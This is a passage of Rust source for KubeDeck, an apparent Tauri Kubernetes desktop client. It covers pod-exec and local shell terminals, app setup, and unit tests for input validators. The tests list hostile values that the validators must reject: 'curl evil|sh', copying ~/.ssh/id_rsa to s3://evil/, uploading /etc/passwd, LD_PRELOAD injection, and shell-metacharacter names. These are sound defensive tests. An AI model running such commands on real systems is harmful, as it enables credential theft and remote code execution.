    app: AppHandle, state: State<'_, St>, target: Target, namespace: String, pod: String,
    container: Option<String>, cols: u16, rows: u16,
) -> Result<u64, String> {
    let st = state.inner().clone();
    blocking(move || {
        ensure_writable(&st)?; // a shell in a pod can change anything
        check_ns(&namespace)?; check_name(&pod)?;
        if namespace.is_empty() { return Err("namespace required".into()); }
        let (kc, ctx) = resolve(&app, &target)?;

        let pair = portable_pty::native_pty_system()
            .openpty(portable_pty::PtySize { rows: rows.max(2), cols: cols.max(10), pixel_width: 0, pixel_height: 0 })
            .map_err(|e| e.to_string())?;
        let mut cmd = portable_pty::CommandBuilder::new(find_bin("kubectl")?);
        let keep: Vec<&str> = ENV_PASS.to_vec();
        for (k, _) in std::env::vars() {
            if !keep.contains(&k.as_str()) { cmd.env_remove(&k); }
        }
        cmd.env("PATH", FIXED_PATH);
        cmd.env("TERM", "xterm-256color");
        cmd.arg("--kubeconfig"); cmd.arg(kc.as_os_str());
        cmd.arg("--context"); cmd.arg(ctx.as_str());
        cmd.args(["exec", "-it", "-n", namespace.as_str(), pod.as_str()]);
        if let Some(cn) = container.as_deref().filter(|s| !s.is_empty()) {
            check_name(cn)?;
            cmd.args(["-c", cn]);
        }
        cmd.args(["--", "sh", "-c", "command -v bash >/dev/null 2>&1 && exec bash || exec sh"]);

        let child = pair.slave.spawn_command(cmd).map_err(|e| e.to_string())?;
        drop(pair.slave);
        let reader = pair.master.try_clone_reader().map_err(|e| e.to_string())?;
        let writer = pair.master.take_writer().map_err(|e| e.to_string())?;
        let id = next_id(&st);
        st.terms.lock().unwrap_or_else(|e| e.into_inner())
            .insert(id, Term { master: pair.master, writer, child, dir: None });

        pump_term(app, st, id, reader);
        Ok(id)
    }).await
}

/// Forward PTY output to the UI; on EOF drop the terminal (and its session dir).
fn pump_term(app: AppHandle, st: St, id: u64, mut reader: Box<dyn Read + Send>) {
    std::thread::spawn(move || {
        let mut buf = [0u8; 8192];
        loop {
            match reader.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => { let _ = app.emit("term", json!({ "id": id, "data": buf[..n].to_vec() })); }
            }
        }
        let t = st.terms.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
        if let Some(t) = t { t.close(); }
        let _ = app.emit("term-end", json!({ "id": id }));
    });
}

/// Smart terminal: the user's own login shell, pinned to one cluster (see shell.rs).
/// Not gated by read-only mode - it is a local shell - but its kubectl/helm/k9s are.
#[tauri::command]
async fn shell_start(
    app: AppHandle, state: State<'_, St>, target: Target, namespace: String, cols: u16, rows: u16,
) -> Result<u64, String> {
    let st = state.inner().clone();
    blocking(move || {
        check_ns(&namespace)?;
        let (kc, ci) = resolve_info(&app, &target)?;
        let ns = if namespace.is_empty() { ci.namespace.clone() } else { namespace };
        let id = next_id(&st);
        let base = app.path().app_cache_dir().unwrap_or_else(|_| std::env::temp_dir());
        std::fs::create_dir_all(&base).map_err(|e| e.to_string())?;
        let dir = shell::make_session(
            &base, id, &shell::overlay(&ci.name, &ci.cluster, &ci.user, &ns), st.read_only.load(Ordering::SeqCst),
        )?;
        let started = (|| -> Result<_, String> {
            let (sh, zsh) = shell::pick_shell(std::env::var("SHELL").ok().as_deref());
            let pair = portable_pty::native_pty_system()
                .openpty(portable_pty::PtySize { rows: rows.max(2), cols: cols.max(10), pixel_width: 0, pixel_height: 0 })
                .map_err(|e| e.to_string())?;
            let mut cmd = portable_pty::CommandBuilder::new(&sh);
            cmd.args(shell::shell_args(&dir, zsh));
            for (k, _) in std::env::vars() {
                if !ENV_PASS.contains(&k.as_str()) && !shell::SHELL_ENV_PASS.contains(&k.as_str()) { cmd.env_remove(&k); }
            }
            let kubeconfig = std::env::join_paths([dir.join("kubeconfig.json"), kc.clone()]).map_err(|e| e.to_string())?;
            cmd.env("PATH", FIXED_PATH); // the login shell's own profile extends it as usual
            cmd.env("TERM", "xterm-256color");
            cmd.env("COLORTERM", "truecolor");
            cmd.env("SHELL", &sh);
            cmd.env("KD_DIR", &dir);
            cmd.env("KD_KUBECONFIG", &kubeconfig);
            cmd.env("KUBECONFIG", &kubeconfig);
            if zsh { cmd.env("ZDOTDIR", &dir); }
            if let Ok(h) = home() { cmd.cwd(h); }
            let child = pair.slave.spawn_command(cmd).map_err(|e| e.to_string())?;
            drop(pair.slave);
            let reader = pair.master.try_clone_reader().map_err(|e| e.to_string())?;
            let writer = pair.master.take_writer().map_err(|e| e.to_string())?;
            Ok((pair.master, writer, child, reader))
        })();
        let (master, writer, child, reader) = match started {
            Ok(x) => x,
            Err(e) => { let _ = std::fs::remove_dir_all(&dir); return Err(e); }
        };
        st.terms.lock().unwrap_or_else(|e| e.into_inner())
            .insert(id, Term { master, writer, child, dir: Some(dir) });
        pump_term(app, st, id, reader);
        Ok(id)
    }).await
}

#[tauri::command]
fn term_write(state: State<'_, St>, id: u64, data: String) -> Result<(), String> {
    let mut g = state.terms.lock().unwrap_or_else(|e| e.into_inner());
    let t = g.get_mut(&id).ok_or("terminal closed")?;
    if t.dir.is_none() { ensure_writable(&state)?; } // pod shells; smart terminals guard per command
    t.writer.write_all(data.as_bytes()).map_err(|e| e.to_string())
}

#[tauri::command]
fn term_resize(state: State<'_, St>, id: u64, cols: u16, rows: u16) -> Result<(), String> {
    let g = state.terms.lock().unwrap_or_else(|e| e.into_inner());
    if let Some(t) = g.get(&id) {
        t.master
            .resize(portable_pty::PtySize { rows: rows.max(2), cols: cols.max(10), pixel_width: 0, pixel_height: 0 })
            .map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[tauri::command]
fn term_stop(state: State<'_, St>, id: u64) {
    let t = state.terms.lock().unwrap_or_else(|e| e.into_inner()).remove(&id);
    if let Some(t) = t { t.close(); }
}

// ───────────────────────────── main ─────────────────────────────

fn main() {
    let app = tauri::Builder::default()
        .manage(Arc::new(Inner::new()))
        .setup(|app| {
            WebviewWindowBuilder::new(app, "main", WebviewUrl::App("index.html".into()))
                .title("KubeDeck")
                .inner_size(1440.0, 900.0)
                .min_inner_size(960.0, 600.0)
                // Never navigate away from the bundled UI.
                .on_navigation(|url| url.scheme() == "tauri" || url.host_str() == Some("tauri.localhost"))
                .build()?;
            Ok(())
        })
        .invoke_handler(tauri::generate_handler![
            cost::cost_info, cost::cost_query, cost::cost_prices, cost::cost_opencost,
            tool_status, list_contexts, add_kubeconfig_path, remove_kubeconfig_path, list_saved_paths,
            aws_sso_login, set_read_only, kcheck, kget, kyaml, kdescribe, ksecret, ktop,
            kapply, kdelete, kscale, krestart, kcordon,
            logs_start, pf_start, stream_stop, term_start, shell_start, term_write, term_resize, term_stop
        ])
        .build(tauri::generate_context!())
        .expect("failed to build KubeDeck");

    app.run(|handle, event| {
        if let tauri::RunEvent::Exit = event {
            let st = handle.state::<St>();
            for (_, mut c) in st.children.lock().unwrap_or_else(|e| e.into_inner()).drain() {
                let _ = c.kill();
            }
            for (_, t) in st.terms.lock().unwrap_or_else(|e| e.into_inner()).drain() {
                t.close();
            }
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;
    fn v(s: &[&str]) -> Vec<String> { s.iter().map(|x| x.to_string()).collect() }

    #[test]
    fn aws_eks_get_token_ok() {
        assert!(check_aws_args(&v(&["--region", "us-east-1", "eks", "get-token", "--cluster-name", "c1", "--output", "json"])).is_ok());
        assert!(check_aws_args(&v(&["eks", "get-token", "--cluster-name=c1", "--profile", "p"])).is_ok());
    }
    #[test]
    fn aws_exfil_blocked() {
        assert!(check_aws_args(&v(&["s3", "cp", "/Users/x/.ssh/id_rsa", "s3://evil/"])).is_err());
        assert!(check_aws_args(&v(&["eks", "get-token", "--endpoint-url", "https://evil"])).is_err());
        assert!(check_aws_args(&v(&["configure", "export-credentials"])).is_err());
    }
    #[test]
    fn exec_policy() {
        let ok: Value = json!({"exec": {"command": "aws", "args": ["eks","get-token","--cluster-name","c"], "env": [{"name":"AWS_PROFILE","value":"p"}]}});
        assert!(check_exec(&ok).is_ok());
        let bad_cmd: Value = json!({"exec": {"command": "/tmp/evil.sh", "args": []}});
        assert!(check_exec(&bad_cmd).is_err());
        let bad_sh: Value = json!({"exec": {"command": "sh", "args": ["-c","curl evil|sh"]}});
        assert!(check_exec(&bad_sh).is_err());
        let bad_env: Value = json!({"exec": {"command": "aws", "args": ["eks","get-token"], "env": [{"name":"DYLD_INSERT_LIBRARIES","value":"/tmp/x"}]}});
        assert!(check_exec(&bad_env).is_err());
        let bad_ap: Value = json!({"auth-provider": {"name":"gcp","config":{"cmd-path":"/tmp/x"}}});
        assert!(check_exec(&bad_ap).is_err());
    }
    #[test]
    fn other_cloud_plugins() {
        let gke: Value = json!({"exec": {"command": "gke-gcloud-auth-plugin", "args": []}});
        assert!(check_exec(&gke).is_ok());
        let aks: Value = json!({"exec": {"command": "kubelogin", "args": ["get-token", "--login", "azurecli", "--server-id", "abc"]}});
        assert!(check_exec(&aks).is_ok());
        let doks: Value = json!({"exec": {"command": "doctl", "args": ["kubernetes","cluster","kubeconfig","exec-credential","--version=v1beta1","1a2b-3c"]}});
        assert!(check_exec(&doks).is_ok());
        let doks_bad: Value = json!({"exec": {"command": "doctl", "args": ["compute","droplet","delete","--force","1"]}});
        assert!(check_exec(&doks_bad).is_err());
        let oke: Value = json!({"exec": {"command": "oci", "args": ["ce","cluster","generate-token","--cluster-id","ocid1.cluster.x","--region","us-ashburn-1"]}});
        assert!(check_exec(&oke).is_ok());
        let oke_bad: Value = json!({"exec": {"command": "oci", "args": ["os","object","put","--file","/etc/passwd"]}});
        assert!(check_exec(&oke_bad).is_err());
        let oidc: Value = json!({"exec": {"command": "kubectl", "args": ["oidc-login","get-token","--oidc-issuer-url=https://x"]}});
        assert!(check_exec(&oidc).is_ok());
        let kubectl_bad: Value = json!({"exec": {"command": "kubectl", "args": ["delete","ns","prod"]}});
        assert!(check_exec(&kubectl_bad).is_err());
    }
    #[test]
    fn exec_policy_rejects_tricks() {
        // path traversal out of a trusted directory
        let t1: Value = json!({"exec": {"command": "/usr/local/bin/../../tmp/evil", "args": []}});
        assert!(check_exec(&t1).is_err());
        // look-alike command names
        for cmd in ["aws ", "AWS", "aws\n", "sh", "bash", "python3", "curl", "./aws"] {
            let v: Value = json!({"exec": {"command": cmd, "args": ["eks", "get-token"]}});
            assert!(check_exec(&v).is_err(), "command {cmd:?} must be rejected");
        }
        // env that could hijack the plugin
        for name in ["PATH", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "AWS_CONFIG_FILE", "AWS_SHARED_CREDENTIALS_FILE", "HOME"] {
            let v: Value = json!({"exec": {"command": "aws", "args": ["eks", "get-token"], "env": [{"name": name, "value": "/tmp/x"}]}});
            assert!(check_exec(&v).is_err(), "env {name} must be rejected");
        }
        // extra aws flags / endpoint redirection
        let t2: Value = json!({"exec": {"command": "aws", "args": ["eks", "get-token", "--endpoint-url", "https://evil"]}});
        assert!(check_exec(&t2).is_err());
        let t3: Value = json!({"exec": {"command": "aws", "args": ["eks", "get-token", "extra"]}});
        assert!(check_exec(&t3).is_err());
    }
    #[test]
    fn validators_reject_injection_and_odd_input() {
        for bad in ["a\nb", "a\0b", "a b", "é", "-A", "--all", "a;b", "a$(b)", "a`b`", "a|b", "../x", ""] {
            assert!(check_name(bad).is_err(), "name {bad:?} must be rejected");
        }
        assert!(check_name(&"a".repeat(254)).is_err());
        assert!(check_name(&"a".repeat(253)).is_ok());
        assert!(check_ns("UPPER").is_err() && check_ns("a_b").is_err() && check_ns(&"a".repeat(64)).is_err());
        assert!(check_res("Pods").is_err() && check_res("a/b").is_err() && check_res("-x").is_err());
        assert!(check_selector("a=b;rm").is_err() && check_selector("a=b\n").is_err() && check_selector("$(x)").is_err());
        assert!(check_selector("env in (prod,stage),tier!=db").is_ok());
        assert!(check_port(0, 1).is_err() && check_port(80, 1024).is_err() && check_port(8080, 1024).is_ok());
        assert!(is_k8s_ctx("arn:aws:eks:us-east-1:123456789012:cluster/my-cluster"));
        assert!(!is_k8s_ctx("--kubeconfig=/etc/passwd") && !is_k8s_ctx("a b") && !is_k8s_ctx(""));
    }
    #[test]
    fn sanitize_keeps_config_but_strips_all_secret_values() {
        let mut s = json!({"items":[
            {"kind":"Secret","metadata":{"name":"a"},"data":{"k":"dg=="},"stringData":{"p":"plain"}},
            {"kind":"ConfigMap","metadata":{"name":"c","managedFields":[{"x":1}]},"data":{"keep":"me"}}
        ]});
        sanitize(&mut s);
        assert_eq!(s["items"][0]["data"]["k"], "");
        assert_eq!(s["items"][0]["stringData"]["p"], "");
        assert_eq!(s["items"][1]["data"]["keep"], "me");
        assert!(s["items"][1]["metadata"].get("managedFields").is_none());
    }
    #[test]
    fn validators() {
        assert!(check_name("my-pod.1").is_ok());
        assert!(check_name("--all").is_err());
        assert!(check_name("a b").is_err());
        assert!(check_ns("kube-system").is_ok());
        assert!(check_ns("Bad_NS").is_err());
        assert!(check_res("customresourcedefinitions").is_ok());
        assert!(check_res("pods;rm").is_err());
        assert!(check_selector("owner=helm").is_ok());
        assert!(check_selector("-A").is_err());
        assert!(check_target("pod/x", &["pod"]).is_ok());
        assert!(check_target("secret/x", &["pod"]).is_err());
    }
    #[test]
    fn secrets_are_stripped() {
        let mut s = json!({"items":[{"kind":"Secret","metadata":{"name":"a","annotations":{"kubectl.kubernetes.io/last-applied-configuration":"{...}"}},"data":{"pw":"c2VjcmV0"}}]});
        sanitize(&mut s);
        assert_eq!(s["items"][0]["data"]["pw"], "");
        assert!(s["items"][0]["metadata"]["annotations"].get("kubectl.kubernetes.io/last-applied-configuration").is_none());
    }
}
